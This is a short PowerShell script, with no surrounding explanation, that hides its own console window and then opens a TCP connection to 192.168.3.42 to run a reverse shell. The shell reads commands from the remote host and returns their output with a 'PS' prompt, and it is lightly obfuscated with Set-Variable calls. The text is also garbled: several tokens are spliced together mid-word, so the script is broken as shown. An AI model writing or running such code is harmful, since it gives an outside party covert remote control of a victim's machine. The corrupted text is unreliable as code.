$t = '[DllImport("user32.dll")] public static extern bool ShowWindow(int handle, int state);'
add-type -name win -member $t -namespace native
[native.win]::ShowWindow(([System.Diagnostics.Process]::GetCurrentProcess() | Get-Process).MainWindowHandle, 0)
Set-Variable -Value (New-Object System.Net.Sockets.TCPClient("192.168.3.42",9]]$bytes = 0..65535|%{0};while((Set-Variable -Name i -Value ($stream.Read($bypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i));Set-Variable -Valulue ($sendback + "PS " + (pwd).Path + "> ");Set-Variable -Name sendbyte -Valudbyte.Length);$stream.Flush()};$client.Close()
